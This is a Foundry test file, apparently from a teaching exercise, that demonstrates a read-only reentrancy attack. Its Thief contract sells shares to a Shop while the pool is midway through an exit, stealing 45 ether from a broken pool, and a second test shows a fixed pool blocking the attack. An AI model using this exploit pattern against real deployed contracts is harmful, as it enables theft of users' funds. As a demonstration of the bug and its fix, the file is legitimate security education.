// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {Pool, BrokenPool, FixedPool, Shop} from "../src/02-ReadOnlyReentrancy.sol";

contract Thief {
    Pool private immutable pool;
    Shop private immutable shop;

    constructor(Pool pool_, Shop shop_) {
        (pool, shop) = (pool_, shop_);
    }

    function attack() external payable {
        pool.join{value: msg.value}();
        pool.approve(address(shop), type(uint256).max);
        pool.exit(90 ether); // of 100 shares
    }

    receive() external payable {
        if (msg.sender == address(pool)) shop.sell(10 ether); // the pool is halfway through exit
    }
}

contract ReadOnlyReentrancyTest is Test {
    function attack(Pool pool) private returns (Shop shop, Thief thief) {
        pool.join{value: 10 ether}(); // other people's money
        shop = new Shop{value: 60 ether}(pool);
        thief = new Thief(pool, shop);
    }

    function test_broken_pool_makes_the_shop_overpay_by_45_ether() public {
        (Shop shop, Thief thief) = attack(new BrokenPool());
        thief.attack{value: 100 ether}();
        assertEq(address(thief).balance, 145 ether);
        assertEq(address(shop).balance, 5 ether); // it paid 55 for 10 shares
        assertEq(shop.pool().price(), 1 ether); // and one share is worth 1 again
        emit log_named_decimal_uint("stolen ether", address(thief).balance - 100 ether, 18);
    }

    function test_fixed_pool_gives_no_price_while_it_is_busy() public {
        (Shop shop, Thief thief) = attack(new FixedPool());
        vm.expectRevert("send failed");
        thief.attack{value: 100 ether}();
        assertEq(address(shop).balance, 60 ether);
        emit log_named_decimal_uint("stolen ether", address(thief).balance, 18);
    }
}
